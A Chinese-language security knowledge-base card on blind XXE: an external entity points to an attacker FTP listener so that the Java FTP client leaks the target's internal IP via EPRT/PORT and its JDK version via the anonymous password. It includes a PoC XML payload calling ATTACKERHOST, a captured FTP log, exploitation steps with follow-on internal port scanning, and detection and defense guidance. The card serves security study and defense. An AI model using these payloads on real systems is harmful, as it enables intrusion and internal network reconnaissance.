---
id: web-generic-xxe-ftp-oob-eprt-internal-ip-disclosure
title: 盲 XXE 外部实体 ftp:// 回连泄露目标内网 IP 与网段：Java FTP 客户端 EPSV 应答不匹配回退主动模式发 EPRT |1|<内网IP>|<端口>|，PASS 顺带泄露 JDK 版本
type: scenario
domain: web
path: web/generic/xxe
technique: xxe-ftp-oob-eprt-internal-ip-disclosure
tags:
- xxe
- blind-xxe
- oob
- ftp
- eprt
- active-mode
- internal-ip
- internal-network
- java
- jdk-version
- recon
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1515
  verified_at: '2026-12-22T08:04:28+08:00'
  notes: 已对照原文全文与3张本地截图核对：盲 XXE 外部参数实体 ftp:// 回连监听端口，日志 USER anonymous / PASS Java1.8.0_60@ / EPSV ALL / EPSV 应答不匹配回退主动模式 EPRT 接内网 10.10.13.37 端口 38505 及 PORT 10,10,13,37,150,105；原文据此推 10.10.x.x 网段并改用报错 oracle 复扫；与原文一致；无译源/作者/公司名入卡；dedup 仅命中自身与 related(同机制直连 URL 抓取卡入口不同)。
url: /docs/web/generic/xxe/web-generic-xxe-ftp-oob-eprt-internal-ip-disclosure/
draft: false
kb_aliases:
- XXE 发现内网 IP
- XXE FTP 泄露内网网段
- EPRT 内网 IP 泄露
- xxe-ftp-server.rb 内网 IP
- XXE 回连 EPRT
- FTP 匿名 PASS Java 版本
- 盲 XXE 内网地址发现
---

## 一句话结论

盲 XXE 能出网时，把外部参数实体指向 `ftp://<攻击者>:2121/` 并在攻击者主机起一个记录所有 FTP 命令的监听（如公开的 xxe-ftp-server.rb）：Java 的 FTP URL 处理器匿名登录（`PASS Java1.8.0_60@` 顺带泄露 JDK 版本）；由于监听端对 `EPSV ALL`/`EPSV` 的应答不是 227/229 形式，客户端回退主动模式并发 `EPRT |1|<目标内网 IP>|<本地端口>|`（必要时退化为 `PORT a,b,c,d,p1,p2`），把目标内网地址与网段（原文实测 10.10.13.37，推断 10.10.x.x）直接留在 FTP 日志里；拿到内网 IP 后即可用同一 XXE 的报错 oracle 对内网主机复扫端口。

## 原理

- **外部实体即 FTP 客户端**：XXE 的 `SYSTEM "ftp://<攻击者>:2121/"` 在解析时被交给 Java 的 ftp URL 处理器；客户端先匿名登录：`USER anonymous`、`PASS Java1.8.0_60@`（密码位是 JDK 版本串）、`TYPE A`。这一步已经泄露了「目标为 Java 栈 + 版本」。
- **被动协商失败**：Java `FtpClient` 接着发 `EPSV ALL`、`EPSV`（或 `PASV`）要求被动模式。原文的 xxe-ftp-server.rb 对每条命令都应答 `230 more data please!`，不是 `229 ... (|||port|)` / `227 ... (h1,h2,h3,h4,p1,p2)` 的地址应答，客户端按 `EPSV failed`/`PASV failed` 前缀判定被动模式失败，于是回退主动模式。
- **主动模式自报内网地址**：回退分支在本机开临时监听端口，并发出 `EPRT |1|<客户端本端地址>|<端口>|`（IPv6 用 2；EPRT 不被接受再退化 `PORT h1,h2,h3,h4,p1,p2`）。命令里的地址是客户端到 FTP 服务器的本地接口地址（`getLocalAddress()`），在 NAT/防火墙后仍是私网地址，因此内网 IP 被送给了攻击者的 FTP 服务。
- **原文观测**：FTP 日志出现 `EPRT |1|10.10.13.37|38505|`，随后还有 `LIST`、`PORT 10,10,13,37,150,105`（`150*256+105=38505`）。由 10.10.13.37 可推内网网段约 10.10.x.x；而且目标内网到外网 FTP 直通，说明出外网无过滤（若拿到 shell 很有价值）。
- **再利用**：原文把之前仅能扫 127.0.0.1 的盲 XXE 端口扫描（外部实体 http/https/ftp 协议矩阵 + 错误文本差异）改为以 10.10.13.37 为目标重跑，发现 8080 等端口还对全部接口监听，可继续 SSRF 式识别内网其他应用。
- **与通用 Java FTP 客户端的同源性**：该行为源于 JDK `FtpClient.openDataConnection()` 的被动失败回退逻辑（详见关联 SSRF 卡）；本卡的场景是借盲 XXE 外部实体把该客户端“引”到攻击者 FTP 上。

## 触发条件

- 存在盲 XXE，解析器允许 DOCTYPE、外部参数实体；URL 处理器支持 `ftp://`（Java 常见）。
- 目标可出网到攻击者的 FTP 监听端口（原文为 2121）。
- 监听端对 `EPSV ALL`/`EPSV`/`PASV` 的应答不匹配 227/229（或直接拒绝），从而触发主动模式回退。
- 目标处于 NAT/内网（有可泄露的私网地址），且未使用 SOCKS 代理（代理下不触发回退）。
- 攻击者能读到 FTP 控制命令日志。

## 利用步骤

1. 在攻击者主机运行 `ruby xxe-ftp-server.rb`（默认监听 2121，逐条打印收到的 FTP 命令）。
2. 向盲 XXE 点提交 XML，把参数实体 `%one;` 指向 `ftp://<攻击者主机>:2121/`（原文 payload 还写了 `%two;`、`%four;`、`%five;`，所给片段未展示这些实体定义，按原文照录）。
3. 读 FTP 日志：`USER anonymous` → `PASS Java1.8.0_60@`（JDK 版本）→ `TYPE A` → `EPSV ALL` → `EPSV` → `EPRT |1|10.10.13.37|38505|`（内网 IP + 本地端口）→ `LIST` → `PORT 10,10,13,37,150,105`。
4. 由内网 IP 推断网段（如 10.10.x.x）；也可换其它 file 路径/实体观察更多命令确认回连稳定。
5. 以该内网 IP 为目标，用 XXE 报错端口扫描复扫（http/https/ftp 协议矩阵见关联卡），定位内网其它服务。
6. 若想确认 FTP 日志里的 `&` 状态，可用 `ncat`/抓包对拍；原文另以同样的 FTP 日志确认目标内网段内还有其它监听 8080 的接口。

## PoC

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [
  <!ENTITY % one SYSTEM "ftp://ATTACKERHOST:2121/">
  %one;
  %two;
  %four;
  %five;
]>
```

```text
ruby xxe-ftp-server.rb
FTP. New client connected
< USER anonymous
< PASS Java1.8.0_60@
> 230 more data please!
< TYPE A
> 230 more data please!
< EPSV ALL
> 230 more data please!
< EPSV
> 230 more data please!
< EPRT |1|10.10.13.37|38505|
> 230 more data please!
< LIST
< PORT 10,10,13,37,150,105
! PORT received
> 200 PORT command ok
< LIST
```

说明：日志中的 10.10.13.37 为原文测试环境的内网地址；攻击者侧亦可用任意会打印控制命令的 FTP 实现（只要能对 EPSV/PASV 给出非 227/229 应答即可触发回退）。`PASS Java1.8.0_60@` 佐证目标 JDK 版本。

## 变体与关联

- 同机制、直接 URL 抓取场景（含 JDK `FtpClient` 源码级解释）：[[web-generic-ssrf-java-ftp-client-pasv-reject-active-eprt-internal-ip-leak]]——该卡是应用自己连接攻击者 FTP 的原生 SSRF/URL 场景；本卡是盲 XXE 外部实体触发，触发入口与观测方式（XML DOCTYPE + FTP 日志）不同。
- 同 XXE FTP OOB 族：[[web-generic-xxe-java-ftp-oob-jdk-version]]（FTP 匿名 PASS 泄露 JDK 版本、JDK 换行限制与外带）、[[web-generic-xxe-ftp-userinfo-user-command-oob-exfil]]（FTP userinfo 位外带文件内容）、[[web-generic-xxe-axis-servlet-soap-endpoint-ftp-oob]]（AxisServlet 入口 + FTP 外带）。
- 通用盲 XXE OOB：[[web-generic-xxe-oob-exfil]]。
- 拿到内网 IP 后的端口扫描 oracle：[[web-generic-xxe-java-jaxb-eclipselink-error-oracle-portscan]]（http/https/ftp 协议矩阵）、[[web-generic-xxe-external-entity-internal-port-scan]]（PHP/libxml 错误差异）。
- 其它内网主机发现思路：[[web-generic-xxe-php-filter-base64-intranet-host-discovery]]（读内网配置后按 IP 遍历）、[[web-generic-xxe-php-filter-ssrf-internal-lfi-chain]]（读 `/proc/net/arp`）。
- 边界：解析器不支持 `ftp://`、监听端正确给出 229/227（被动模式成功）或客户端经 SOCKS 代理时不回退主动模式；出网 FTP 被阻断则不成立。

## 检测与防御

- 禁用 DOCTYPE 与外部实体/外部参数实体（`disallow-doctype-decl` 等）；XML 解析器 URL 处理器做协议白名单，非必要不开放 `ftp://`。
- 出站管控：限制应用主机主动外连 FTP（尤其非 21 端口）；对出口流量检测 `EPRT`/`PORT` 中出现的私网地址（10./172.16-31./192.168.）与 `USER anonymous` + `PASS Java...@` 组合。
- 检测：XML 请求体出现 `ftp://`、`<!ENTITY %`；解析进程对外发起 FTP 会话；FTP 日志出现 `EPRT |1|<私网IP>|`、`PORT` 指向私网网段；随后同一来源对内网 IP 的批量端口连接。
- 响应：封禁相关外联、隔离主机，排查同一 XXE 点是否已被用于文件读取或其它 OOB 外带。
